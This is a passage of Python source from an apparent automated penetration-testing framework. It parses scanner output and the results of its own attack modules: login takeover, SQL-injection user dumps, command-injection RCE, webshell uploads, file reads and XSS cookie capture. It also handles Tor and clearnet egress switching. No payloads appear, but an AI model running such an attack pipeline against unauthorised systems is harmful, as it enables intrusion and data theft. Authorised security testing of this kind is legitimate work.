                    source=evidence_id,
                    note=f"alternate HTTPS ports open: {', '.join(tls_alt)}",
                )
            alt_http = [
                p for p in ports_for_tags if p.split("/", 1)[0] in _HTTP_ALT_PORTS
            ]
            if alt_http:
                upsert_finding(
                    state,
                    tag="http_alt_ports",
                    source=evidence_id,
                    note=f"alternate HTTP ports open: {', '.join(alt_http)}",
                )
            # nmap -sV: 8080 as ssl/http means fingerprint over https://HOST:8080
            for port in sorted(_HTTP_ALT_PORTS):
                if any(p.split("/", 1)[0] == port for p in ports_for_tags) and _nmap_alt_port_needs_https(
                    output, port
                ):
                    upsert_finding(
                        state,
                        tag="http_alt_needs_https",
                        source=evidence_id,
                        note=f":{port} speaks TLS (nmap ssl/http) — use https://HOST:{port}",
                    )
            if "-sv" in command.lower().replace(" ", ""):
                upsert_finding(
                    state,
                    tag="service_versions",
                    source=evidence_id,
                    note=note,
                )
            # Service-aware tags for Stage 2 (FTP/MySQL/product → searchsploit).
            # Tarpit noise: never invent ftp/mysql/redis from thousands of fake opens.
            if not is_noise:
                for row in _parse_nmap_service_products(output):
                    port = row.get("port", "")
                    service = row.get("service", "")
                    product = _sanitize_nmap_product(row.get("product", ""))
                    if port == "21" or service.startswith("ftp"):
                        upsert_finding(
                            state,
                            tag="ftp_service",
                            source=evidence_id,
                            note=f"FTP open on {port}/tcp"
                            + (f": {product}" if product else ""),
                        )
                    if port == "3306" or service in {"mysql", "mariadb"} or service.startswith(
                        "mysql"
                    ):
                        upsert_finding(
                            state,
                            tag="mysql_service",
                            source=evidence_id,
                            note=(
                                f"MySQL/MariaDB listener on {port}/tcp"
                                + (f": {product}" if product else "")
                                + " — external access may be filtered; CONFIRM dump recipes available (R2)"
                            ),
                        )
                    if port == "6379" or service.startswith("redis"):
                        upsert_finding(
                            state,
                            tag="redis_service",
                            source=evidence_id,
                            note=f"Redis open on {port}/tcp"
                            + (f": {product}" if product else ""),
                        )
                    if product and len(product) >= 4:
                        upsert_finding(
                            state,
                            tag="service_product",
                            source=evidence_id,
                            note=f"{port}/tcp {service}: {product}",
                        )
            # App-class / hypothesis sync from -sV product banners (Weblogic/Redis/…).
            sync_app_class_and_hypotheses(state, approved_targets=approved_targets)
        elif ports and conclusive:
            # Non-open states observed (filtered/closed/open|filtered) — honest note only.
            note = f"ports observed (none open): {', '.join(ports[:8])}"
            upsert_finding(state, tag="ports", source=evidence_id, note=note)
            if "-sv" in command.lower().replace(" ", ""):
                upsert_finding(
                    state,
                    tag="service_versions",
                    source=evidence_id,
                    note="light -sV probe completed; no open ports parsed",
                )
    elif binary == "whatweb" and conclusive:
        summary = _parse_whatweb_summary(output)
        _maybe_record_tor_edge_acl(
            state,
            evidence_id=evidence_id,
            output=output or summary,
            command=command,
        )
        scheme = "https" if "https://" in command.lower() else "http"
        url_match = re.search(r"https?://[^\s]+", command, re.IGNORECASE)
        url_path = "/"
        url_port = ""
        if url_match:
            parsed = urlparse(url_match.group(0))
            url_path = parsed.path or "/"
            url_port = str(parsed.port or "")
        # Mark confirmed 404 paths so Stage 2 nuclei/path probes skip them.
        if url_path not in {"", "/"} and (
            re.search(r"\[404\s+Not\s+Found\]", output or "", re.I)
            or re.search(r"(?i)\b404\s+Not\s+Found\b", output or "")
        ):
            mark_path_404(state, url_path, source=evidence_id)
        path_note = ""
        if url_path not in {"", "/"}:
            path_note = f" path {url_path}"
        elif url_port and (url_port in _HTTP_ALT_PORTS or url_port in _TLS_ALT_PORTS):
            path_note = f" :{url_port}"
        note_prefix = f"{scheme}{path_note}"
        https_required = scheme == "http" and url_port in _HTTP_ALT_PORTS and _whatweb_says_https_required(
            output
        )
        if https_required:
            upsert_finding(
                state,
                tag="http_alt_needs_https",
                source=evidence_id,
                note=(
                    f":{url_port} rejected plain HTTP (TLS required) — "
                    f"fingerprint https://…:{url_port} next"
                ),
            )
            upsert_finding(
                state,
                tag="web_alt_http_rejected",
                source=evidence_id,
                note=f"{note_prefix}: plain HTTP rejected; use HTTPS",
            )
            # Do not mark http_alt_fingerprint — that would skip the HTTPS alt probe.
        else:
            state.findings.append(
                {
                    "tag": "web_fingerprint",
                    "source": evidence_id,
                    "note": f"{note_prefix}: {summary}" if summary else f"{note_prefix}: whatweb evidence",
                }
            )
            # N56: PHP2Shell version-gate from whatweb PHP[x.y.z] (≠ Access).
            try:
                from blazar_core.php2shell import maybe_stamp_php2shell_candidate

                maybe_stamp_php2shell_candidate(
                    state,
                    output=f"{summary}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N61: DefaultCreds fingerprint → login_candidate (defaults≠Access).
            try:
                from blazar_core.default_creds import maybe_stamp_default_creds_candidate

                maybe_stamp_default_creds_candidate(
                    state,
                    output=f"{summary}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                    merge_content_paths_fn=merge_content_paths,
                )
            except Exception:  # noqa: BLE001
                pass
            # N63: PeiQi/Goby selective CVE candidate (fingerprint≠Access).
            try:
                from blazar_core.peiqi_goby_cve import maybe_stamp_peiqi_goby_candidate

                maybe_stamp_peiqi_goby_candidate(
                    state,
                    output=f"{summary}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N67: CISA KEV candidate (KEV/fingerprint≠Access).
            try:
                from blazar_core.kev_feed import maybe_stamp_kev_candidate

                maybe_stamp_kev_candidate(
                    state,
                    output=f"{summary}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N72: trusted CVE intel stamp (intel≠Access; fast retest later).
            try:
                from blazar_core.cve_intel import (
                    maybe_stamp_cve_intel_from_fingerprint,
                )

                maybe_stamp_cve_intel_from_fingerprint(
                    state,
                    output=f"{summary}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N64: Node/Express/Next stack → proto/SSRF/deser deepen (≠Access).
            try:
                from blazar_core.nodejs_recipes import (
                    maybe_stamp_nodejs_stack_candidate,
                )

                maybe_stamp_nodejs_stack_candidate(
                    state,
                    output=f"{summary}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                    merge_content_paths_fn=merge_content_paths,
                )
            except Exception:  # noqa: BLE001
                pass
            if url_port and url_port in _HTTP_ALT_PORTS:
                upsert_finding(
                    state,
                    tag="http_alt_fingerprint",
                    source=evidence_id,
                    note=f"{scheme}://…:{url_port}: {summary or 'whatweb evidence'}",
                )
                if scheme == "https":
                    upsert_finding(
                        state,
                        tag="web_alt_8080_https" if url_port == "8080" else "https_alt_fingerprint",
                        source=evidence_id,
                        note=f"https://…:{url_port}: {summary or 'whatweb evidence'}",
                    )
            if url_port and url_port in _TLS_ALT_PORTS and scheme == "https":
                upsert_finding(
                    state,
                    tag="https_alt_8443" if url_port == "8443" else "https_alt_fingerprint",
                    source=evidence_id,
                    note=f"https://…:{url_port}: {summary or 'whatweb evidence'}",
                )
                upsert_finding(
                    state,
                    tag="http_alt_fingerprint",
                    source=evidence_id,
                    note=f"https://…:{url_port}: {summary or 'whatweb evidence'}",
                )
        if not https_required and _detect_directory_listing(output):
            upsert_finding(
                state,
                tag="directory_listing",
                source=evidence_id,
                note=f"{note_prefix}: Index of / or directory listing observed",
            )
            upsert_finding(
                state,
                tag="index_of",
                source=evidence_id,
                note=f"{note_prefix}: Index of / observed",
            )
        if not https_required and _whatweb_shows_basic_auth(output):
            upsert_finding(
                state,
                tag="basic_auth",
                source=evidence_id,
                note=f"{note_prefix}: HTTP Basic / WWW-Authenticate challenge observed",
            )
            upsert_finding(
                state,
                tag="auth_required",
                source=evidence_id,
                note=f"{note_prefix}: authentication required (401/Basic)",
            )
            # Do not upsert login_candidate here — Basic/401 is not a form login.
            # auth_protected_paths already harvests the path from basic_auth notes.
        # Werkzeug / Flask debug console — high-value exposure (not WebLogic).
        out_low = (output or "").lower()
        if not https_required and (
            "werkzeug debugger" in out_low
            or "console // werkzeug" in out_low
            or ("werkzeug" in out_low and "debugger" in out_low)
        ):
            dbg_path = url_path if url_path not in {"", "/"} else "/console"
            upsert_finding(
                state,
                tag="debug_console",
                source=evidence_id,
                note=(
                    f"Werkzeug/Flask debugger exposed at {dbg_path} "
                    "(interactive console — high impact if reachable)"
                ),
            )
            upsert_finding(
                state,
                tag="werkzeug_debugger",
                source=evidence_id,
                note=f"{note_prefix}: Werkzeug debugger title/fingerprint",
            )
            upsert_finding(
                state,
                tag="code_injection_candidate",
                source=evidence_id,
                note=f"interactive debug console at {dbg_path} (code-execution surface)",
            )
            # U1: banner/fingerprint ≠ Access — need execution oracle after PIN/console use.
            _record_access_proof(
                state,
                source=evidence_id,
                note=(
                    f"debug console surface: Werkzeug debugger at {dbg_path} "
                    "(manual RCE / code-injection risk; no auto PIN crack)"
                ),
                signal_only=True,
            )
        # App-class Stage 2 after whatweb title/fingerprint.
        if not https_required:
            maybe_stamp_web_surface_gates(state)
            sync_app_class_and_hypotheses(state, approved_targets=approved_targets)
    elif binary in {"sslscan", "testssl.sh", "testssl"} and conclusive:
        summary = _parse_sslscan_summary(output) if binary == "sslscan" else " ".join(
            (output or "").split()
        )[:180]
        if summary:
            upsert_finding(
                state,
                tag="tls_review",
                source=evidence_id,
                note=summary if binary == "sslscan" else f"testssl: {summary}",
            )
            if binary == "sslscan":
                upsert_finding(
                    state,
                    tag="sslscan_done",
                    source=evidence_id,
                    note="sslscan completed",
                )
    elif binary == "nuclei":
        # Silent nuclei with no matches often yields empty stdout — still a result.
        refused = "[not executed]" in lowered_out
        if not refused:
            hits = _parse_nuclei_hits(output)
            if hits:
                upsert_finding(
                    state,
                    tag="nuclei_hits",
                    source=evidence_id,
                    note="; ".join(hits[:8]),
                )
                fingerprints, others = _partition_nuclei_hits(hits)
                if fingerprints:
                    upsert_finding(
                        state,
                        tag="nuclei_fingerprint",
                        source=evidence_id,
                        note="; ".join(fingerprints[:8]),
                    )
                    # Version/fingerprint matches are signals only — never access_proof / RCE.
                    _record_access_proof(
                        state,
                        source=evidence_id,
                        note=(
                            "nuclei fingerprint/version match (not confirmed RCE): "
                            + fingerprints[0][:180]
                        ),
                        signal_only=True,
                    )
                oracle_snip = _nuclei_rce_oracle_snippet(output)
                has_oracle = bool(oracle_snip)
                if others:
                    if has_oracle:
                        # U1: stamp note must carry the oracle (uid=/OAST), not
                        # only the template URL — else note_qualifies rejects
                        # scanner-only "nuclei …" wording and skips access_proof.
                        proof_note = (
                            f"nuclei RCE oracle: {oracle_snip} | {others[0][:160]}"
                        )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=proof_note,
                            signal_only=False,
                        )
                        upsert_finding(
                            state,
                            tag="rce_proof",
                            source=evidence_id,
                            note=(
                                "nuclei execution oracle evidenced: "
                                + f"{oracle_snip} | {others[0][:120]}"
                            ),
                        )
                    else:
                        # Template match (even critical/high) ≠ confirmed RCE without oracle.
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=(
                                "nuclei template match (unconfirmed; no RCE oracle): "
                                + others[0][:180]
                            ),
                            signal_only=True,
                        )
                    # U4: CVE ids → cve_candidate for CONFIRM searchsploit chain.
                    from blazar_core.cve_chain import stamp_cve_candidates_from_nuclei

                    stamp_cve_candidates_from_nuclei(
                        state,
                        hits=others,
                        source=evidence_id,
                        upsert_finding_fn=upsert_finding,
                        is_fingerprint_fn=_nuclei_hit_is_fingerprint,
                    )
                elif not fingerprints:
                    # Defensive: hits parsed but partition empty — signal only.
                    _record_access_proof(
                        state,
                        source=evidence_id,
                        note="nuclei template match: " + hits[0][:200],
                        signal_only=True,
                    )
            else:
                upsert_finding(
                    state,
                    tag="nuclei_empty",
                    source=evidence_id,
                    note="nuclei: no medium/high template matches",
                )
            upsert_finding(
                state,
                tag="nuclei_done",
                source=evidence_id,
                note="nuclei scan completed",
            )
            if "/http" in command.lower() or "://" in command:
                upsert_finding(
                    state,
                    tag="path_probe_proposed",
                    source=evidence_id,
                    note="path-targeted nuclei completed",
                )
            cmd_low = command.lower()
            if "xss" in cmd_low:
                upsert_finding(
                    state, tag="xss_tested", source=evidence_id, note="XSS-module path probed"
                )
            if "csrf" in cmd_low:
                upsert_finding(
                    state, tag="csrf_tested", source=evidence_id, note="CSRF-module path probed"
                )
            if "graphql" in cmd_low or "-tags graphql" in cmd_low:
                upsert_finding(
                    state,
                    tag="graphql_tested",
                    source=evidence_id,
                    note="GraphQL endpoint probed",
                )
            if "ssrf" in cmd_low or "redirect" in cmd_low:
                upsert_finding(
                    state, tag="ssrf_tested", source=evidence_id, note="SSRF-candidate path probed"
                )
    elif binary in {"zaproxy", "zap.sh", "zap-baseline.py"} or binary.endswith("zap.sh"):
        refused = "[not executed]" in lowered_out
        if not refused:
            alerts = _parse_zap_alerts(output)
            cmd_low = (command or "").lower()
            is_full = "-quickurl" in cmd_low
            if alerts:
                upsert_finding(
                    state,
                    tag="zap_alerts",
                    source=evidence_id,
                    note="; ".join(alerts[:10]),
                )
                high = any(
                    re.search(r"(?i)\b(?:FAIL|HIGH|CRITICAL|Risk:\s*High)\b", a)
                    for a in alerts
                )
                _record_access_proof(
                    state,
                    source=evidence_id,
                    note="ZAP alert: " + alerts[0][:200],
                    signal_only=not high,
                )
            else:
                upsert_finding(
                    state,
                    tag="zap_empty",
                    source=evidence_id,
                    note="ZAP completed with no parsed alert lines",
                )
            upsert_finding(
                state,
                tag="zap_done",
                source=evidence_id,
                note="OWASP ZAP scan completed",
            )
            if is_full:
                upsert_finding(
                    state,
                    tag="zap_full_done",
                    source=evidence_id,
                    note="ZAP -quickurl attack completed",
                )
            mark_routes_for_command(
                state,
                command,
                status="proven" if alerts else "attempted",
                evidence_id=evidence_id,
                note="ZAP web assessment",
            )
    elif binary == "wpscan":
        refused = "[not executed]" in lowered_out
        if not refused:
            notes = _parse_wpscan_findings(output)
            if notes:
                upsert_finding(
                    state,
                    tag="wpscan_hits",
                    source=evidence_id,
                    note="; ".join(notes[:10]),
                )
                _record_access_proof(
                    state,
                    source=evidence_id,
                    note="WPScan: " + notes[0][:200],
                    signal_only=True,
                )
            upsert_finding(
                state,
                tag="wpscan_done",
                source=evidence_id,
                note="WPScan completed",
            )
            # Sticky wordpress class when scan ran successfully.
            upsert_finding(
                state,
                tag="app_class",
                source=evidence_id,
                note="wordpress",
            )
            mark_routes_for_command(
                state,
                command,
                status="proven" if notes else "attempted",
                evidence_id=evidence_id,
                note="WPScan WordPress assessment",
            )
    elif binary == "blazar-probe":
        refused = "[not executed]" in lowered_out
        if not refused:
            cmd_parts = (command or "").split()
            kind = (cmd_parts[1] if len(cmd_parts) > 1 else "").lower()
            low = (output or "").lower()
            if kind == "xss":
                upsert_finding(
                    state,
                    tag="xss_tested",
                    source=evidence_id,
                    note="XSS reflection probe completed",
                )
                # Executable canary / reflected oracle → xss_confirmed (≠ Access).
                # Probe alone never stamps access_proof; recipes promote to
                # blazar-attack xss on the exact URL for U1 xss_exploited.
                executable = (
                    "executable oracle" in low
                    or "reflected canary" in low
                    or ("javascript: href reflection" in low and "possible" in low)
                )
                if executable:
                    probe_url = ""
                    for tok in (command or "").split():
                        if tok.startswith(("http://", "https://")):
                            probe_url = tok
                            break
                    note = (
                        f"xss_confirmed executable oracle on {probe_url or 'target'} "
                        "(probe≠Access — promote blazar-attack xss)"
                    )
                    upsert_finding(
                        state,
                        tag="xss_confirmed",
                        source=evidence_id,
                        note=note[:400],
                    )
                    # Signal only — never access_proof from probe canary.
                    upsert_finding(
                        state,
                        tag="exploit_signal",
                        source=evidence_id,
                        note=note[:400],
                    )
                    mark_routes_for_command(
                        state,
                        command,
                        status="attempted",
                        evidence_id=evidence_id,
                        note="XSS executable oracle (confirmed≠Access until attack)",
                    )
                elif conclusive:
                    mark_routes_for_command(
                        state,
                        command,
                        status="attempted",
                        evidence_id=evidence_id,
                        note="XSS reflection probe negative",
                    )
            elif kind == "csrf":
                upsert_finding(
                    state,
                    tag="csrf_tested",
                    source=evidence_id,
                    note="CSRF surface probe completed",
                )
                if "state-change without anti-csrf" in low or (
                    "password changed" in low and "csrf" in low and "not confirmed" not in low
                ):
                    _record_access_proof(
                        state,
                        source=evidence_id,
                        note="blazar-probe CSRF: state-change without anti-CSRF token",
                    )
                    mark_routes_for_command(
                        state,
                        command,
                        status="proven",
                        evidence_id=evidence_id,
                        note="CSRF state-change confirmed",
                    )
                elif "csrf_candidate" in low or (
                    "lacks recognized anti-csrf" in low or "lacks anti-csrf" in low
                ):
                    upsert_finding(
                        state,
                        tag="csrf_candidate",
                        source=evidence_id,
                        note="form lacks anti-CSRF token — unconfirmed without state-change",
                    )
                    mark_routes_for_command(
                        state,
                        command,
                        status="attempted",
                        evidence_id=evidence_id,
                        note="CSRF candidate (no state-change proof)",
                    )
                elif conclusive:
                    mark_routes_for_command(
                        state,
                        command,
                        status="attempted",
                        evidence_id=evidence_id,
                        note="CSRF surface probe negative / token present",
                    )
            elif kind == "ssrf":
                upsert_finding(
                    state,
                    tag="ssrf_tested",
                    source=evidence_id,
                    note="SSRF form-field probe completed",
                )
                if "server-side fetch" in low or (
                    "oracle" in low and "ssrf" in low and "no server-side" not in low
                ):
                    _record_access_proof(
                        state,
                        source=evidence_id,
                        note=f"blazar-probe SSRF: {(output or '').splitlines()[0][:280]}",
                    )
                    upsert_finding(
                        state,
                        tag="ssrf_confirmed",
                        source=evidence_id,
                        note="SSRF via URL/reference-like form field (oracle markers)",
                    )
                    mark_routes_for_command(
                        state,
                        command,
                        status="proven",
                        evidence_id=evidence_id,
                        note="SSRF form-field fetch confirmed",
                    )
                elif conclusive:
                    mark_routes_for_command(
                        state,
                        command,
                        status="attempted",
                        evidence_id=evidence_id,
                        note="SSRF form-field probe negative",
                    )
    elif binary == "blazar-egress":
        refused = "[not executed]" in lowered_out
        if not refused:
            success = bool(re.search(r"\bstatus=success\b", lowered_out)) and "status=failed" not in lowered_out
            upsert_finding(
                state,
                tag="egress_fix_done",
                source=evidence_id,
                note="blazar-egress remediation attempted",
            )
            if success:
                upsert_finding(
                    state,
                    tag="egress_remediated",
                    source=evidence_id,
                    note=(output or "")[:300],
                )
            if "needs_operator_clearnet" in lowered_out:
                upsert_finding(
                    state,
                    tag="egress_needs_anonsurf_stop",
                    source=evidence_id,
                    note=(
                        "Operator: sudo anonsurf restart (clearnet gid bypass) or "
                        "sudo anonsurf stop — then re-probe"
                    ),
                )
    elif binary == "anonsurf":
        refused = "[not executed]" in lowered_out
        if not refused:
            if "changeid" in (command or "").lower():
                upsert_finding(
                    state,
                    tag="egress_changeid_done",
                    source=evidence_id,
                    note=(output or "anonsurf changeid completed")[:300],
                )
            cmd_low = (command or "").lower()
            if re.search(
                r"\banonsurf(?:\.orig)?\s+(?:restart|clearnet-bypass)\b", cmd_low
            ):
                upsert_finding(
                    state,
                    tag="egress_clearnet_restart_done",
                    source=evidence_id,
                    note=(output or "anonsurf clearnet-bypass completed")[:300],
                )
                if (
                    "clearnet bypass" in lowered_out
                    or "gid-owner clearnet" in lowered_out
                    or "clearnet-bypass" in cmd_low
                    or "restart" in cmd_low
                ):
                    upsert_finding(
                        state,
                        tag="egress_clearnet_bypass_ready",
                        source=evidence_id,
                        note="Clearnet gid iptables bypass re-applied — enabling BLAZAR_CLEARNET_GID",
                    )
                    try:
                        from egress_remediation import enable_clearnet_process_gid

                        ok_c, note_c = enable_clearnet_process_gid()
                        upsert_finding(
                            state,
                            tag="egress_remediated" if ok_c else "egress_clearnet_bypass_ready",
                            source=evidence_id,
                            note=note_c[:300],
                        )
                    except Exception as exc:  # noqa: BLE001
                        upsert_finding(
                            state,
                            tag="egress_clearnet_bypass_ready",
                            source=evidence_id,
                            note=f"bypass rules ok; setgid deferred: {exc}"[:300],
                        )
            if re.search(r"\banonsurf(?:\.orig)?\s+stop\b", cmd_low) or (
                "anonsurf" in cmd_low and cmd_low.rstrip().endswith("stop")
            ):
                upsert_finding(
                    state,
                    tag="egress_clearnet_done",
                    source=evidence_id,
                    note=(output or "anonsurf stop completed")[:300],
                )
                upsert_finding(
                    state,
                    tag="egress_remediated",
                    source=evidence_id,
                    note="Left Tor transparent proxy — re-probe target on clearnet",
                )
    elif binary == "blazar-attack":
        refused = "[not executed]" in lowered_out
        if not refused:
            cmd_parts = (command or "").split()
            kind = (cmd_parts[1] if len(cmd_parts) > 1 else "").lower()
            low = (output or "").lower()
            # Prefer stdout module= when ASP maps cmdi→lfi (etc.) so tags match impact.
            mod_m = re.search(r"\bmodule=([a-z0-9_]+)\b", low)
            if mod_m:
                reported = mod_m.group(1).strip().lower()
                if reported and reported not in {"unknown", "auto"}:
                    kind = reported
            # No deterministic / built-in module: NON-SUCCESS for scheduling.
            # Consume argv (keep executed_commands) + mark matrix blocked so the
            # walk advances to nuclei/hydra/fallbacks — never loop identical no-op
            # (omegascans wordpress login burn). Do NOT stamp *_attack_done.
            if "no deterministic module" in low or "no built-in module" in low:
                if command_key and command_key not in state.executed_commands:
                    state.executed_commands.append(command_key)
                upsert_finding(
                    state,
                    tag="attack_class_miss",
                    source=evidence_id,
                    note=(
                        f"blazar-attack {kind} no-op — no built-in module "
                        f"(app_class miss); argv consumed, advance to fallbacks"
                    ),
                )
                try:
                    from blazar_core.coverage_matrix import (
                        CELL_BLOCKED,
                        mark_cell_state,
                        recipe_cell_fields,
                    )

                    fields = recipe_cell_fields({"command": command or ""})
                    note_blk = f"no deterministic module ({kind})"
                    mark_cell_state(
                        state,
                        state=CELL_BLOCKED,
                        note=note_blk,
                        **fields,
                    )
                    # Path-local alts + global class-miss (all paths) so app_class
                    # re-seeds cannot fan login across /levelN after first no-op.
                    for alt_vec in ("form_auth", "admin_access", "login"):
                        if alt_vec == fields.get("vector"):
                            continue
                        mark_cell_state(
                            state,
                            path=fields.get("path") or "/",
                            param=fields.get("param") or "",
                            vector=alt_vec,
                            auth_role=fields.get("auth_role") or "",
                            state=CELL_BLOCKED,
                            note=note_blk,
                        )
                    from blazar_core.coverage_matrix import apply_class_miss_vector_blocks

                    apply_class_miss_vector_blocks(
                        state, kind=kind, note=note_blk
                    )
                except Exception:  # noqa: BLE001 — matrix mark must not crash parse
                    pass
            elif "http_unreachable" in low:
                # Fail-fast preflight — tag unreachable; do not stamp *_attack_done
                # so a later successful header probe can unlock Stage 2 again.
                if command_key in state.executed_commands:
                    state.executed_commands = [
                        c for c in state.executed_commands if c != command_key
                    ]
                proof_line = ""
                for line in (output or "").splitlines():
                    if line.lower().startswith("[proof]"):
                        proof_line = line.split("]", 1)[-1].strip()
                        break
                upsert_finding(
                    state,
                    tag="http_unreachable",
                    source=evidence_id,
                    note=(
                        proof_line[:360]
                        or "blazar-attack fail-fast preflight: no HTTP response"
                    ),
                )
            else:
                # Require explicit SUCCESS — never treat FAILED / error lines as success.
                success = bool(re.search(r"\bstatus=success\b", low)) and "status=failed" not in low
                proof_line = ""
                for line in (output or "").splitlines():
                    if line.lower().startswith("[proof]"):
                        proof_line = line.split("]", 1)[-1].strip()
                        break
                proof_note = proof_line or f"blazar-attack {kind} completed"

                def _artifact(name: str) -> str:
                    prefix = f"[artifact:{name}]"
                    for line in (output or "").splitlines():
                        if line.lower().startswith(prefix.lower()):
                            return line.split("]", 1)[-1].strip()
                    return ""

                upsert_finding(
                    state,
                    tag=f"{kind}_attack_done" if kind else "attack_done",
                    source=evidence_id,
                    note=f"blazar-attack {kind} completed",
                )
                if kind == "login":
                    upsert_finding(
                        state,
                        tag="login_attack_done",
                        source=evidence_id,
                        note="offensive login module completed",
                    )
                    if success:
                        upsert_finding(
                            state,
                            tag="admin_access_proven",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        upsert_finding(
                            state,
                            tag="auth_proven",
                            source=evidence_id,
                            note="admin/authenticated session proven",
                        )
                        if _artifact("cookie_names"):
                            upsert_finding(
                                state,
                                tag="session_cookie_ready",
                                source=evidence_id,
                                note=(
                                    "SESSION_COOKIE set after blazar-attack login "
                                    f"(names: {_artifact('cookie_names')}; values never stored)"
                                ),
                            )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=f"admin access proven: {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="admin dashboard access proven",
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="login/prove attempt failed",
                        )
                elif kind == "sqli":
                    # Never tag sqlmap_tested here — that belongs to real sqlmap runs.
                    # Failed module SQLi must leave sqlmap --dump chase open.
                    if success:
                        blind_only = (
                            ("boolean" in proof_note.lower() or "blind" in proof_note.lower())
                            and "dump" not in proof_note.lower()
                            and not (_artifact("users_summary") or _artifact("usernames"))
                        )
                        if blind_only:
                            # Boolean/time oracle = strong injection proof, not dump Access.
                            upsert_finding(
                                state,
                                tag="sqli_blind_proven",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                            mark_routes_for_command(
                                state,
                                command,
                                status="proven",
                                evidence_id=evidence_id,
                                note="blind SQLi boolean/time differential proven",
                            )
                        else:
                            upsert_finding(
                                state,
                                tag="sqli_dumped",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                            users = _artifact("users_summary") or _artifact("usernames")
                            if users:
                                upsert_finding(
                                    state,
                                    tag="data_exfil",
                                    source=evidence_id,
                                    note=f"SQLi user dump (redacted): {users[:300]}",
                                )
                            _record_access_proof(
                                state,
                                source=evidence_id,
                                note=f"SQLi dump: {proof_note[:280]}",
                            )
                            mark_routes_for_command(
                                state,
                                command,
                                status="proven",
                                evidence_id=evidence_id,
                                note="authenticated SQLi dump proven",
                            )
                    elif conclusive:
                        upsert_finding(
                            state,
                            tag="sqlmap_hypothesis",
                            source=evidence_id,
                            note=(
                                "parameterized URL hypothesis: "
                                "SQLi module failed dump — chase sqlmap --dump with SESSION_COOKIE"
                            ),
                        )
                        if (
                            "doesn't exist" in low
                            or "does not exist" in low
                        ) and ("dvwa.users" in low or "table" in low and "users" in low):
                            upsert_finding(
                                state,
                                tag="sqli_db_uninitialized",
                                source=evidence_id,
                                note="lab SQLi DB/table missing — skip dump offers until initialized",
                            )
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="SQLi attack attempted without dump",
                        )
                elif kind == "cmdi":
                    if success:
                        upsert_finding(
                            state,
                            tag="cmdi_rce",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        rce = _artifact("rce_stdout") or _artifact("rce_output")
                        if rce:
                            upsert_finding(
                                state,
                                tag="rce_proof",
                                source=evidence_id,
                                note=f"command injection RCE output: {rce[:300]}",
                            )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=f"CMDi RCE: {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="command injection RCE proven",
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="CMDi attack attempted",
                        )
                elif kind == "upload":
                    if success:
                        upsert_finding(
                            state,
                            tag="webshell_rce",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        shell = _artifact("webshell_path") or _artifact("webshell_url")
                        if shell:
                            upsert_finding(
                                state,
                                tag="webshell_path",
                                source=evidence_id,
                                note=f"webshell planted at {shell[:200]}",
                            )
                        rce = _artifact("rce_stdout") or _artifact("rce_output")
                        if rce:
                            upsert_finding(
                                state,
                                tag="rce_proof",
                                source=evidence_id,
                                note=f"webshell RCE output: {rce[:300]}",
                            )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=f"upload/webshell RCE: {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="webshell RCE proven",
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="upload attack attempted",
                        )
                elif kind == "lfi":
                    if success:
                        upsert_finding(
                            state,
                            tag="lfi_proven",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        item = _artifact("item") or _artifact("lfi_url")
                        if item:
                            upsert_finding(
                                state,
                                tag="data_exfil",
                                source=evidence_id,
                                note=f"Classic ASP file read: {item[:220]}",
                            )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=f"LFI/read: {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="Classic ASP LFI/read proven",
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="LFI attack attempted",
                        )
                elif kind == "xss":
                    upsert_finding(
                        state,
                        tag="xss_tested",
                        source=evidence_id,
                        note="offensive XSS module completed",
                    )
                    if success:
                        upsert_finding(
                            state,
                            tag="xss_exploited",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        # DOM/SPA sink paths → also stamp dom_xss_proven (U1).
                        xss_blob = f"{command} {proof_note}".lower()
                        if re.search(r"(?i)/(?:dom|spa)(?:/|\?|$)", xss_blob):
                            upsert_finding(
                                state,
                                tag="dom_xss_proven",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        poc = _artifact("session_steal_poc")
                        capture_tag = str(_artifact("xss_capture_tag") or "").strip()
                        captured_cookies = str(
                            _artifact("captured_cookies") or ""
                        ).strip()
                        auto_exfil = str(_artifact("auto_exfil") or "").strip()
                        if capture_tag == "xss_session_captured" and captured_cookies:
                            upsert_finding(
                                state,
                                tag="xss_session_captured",
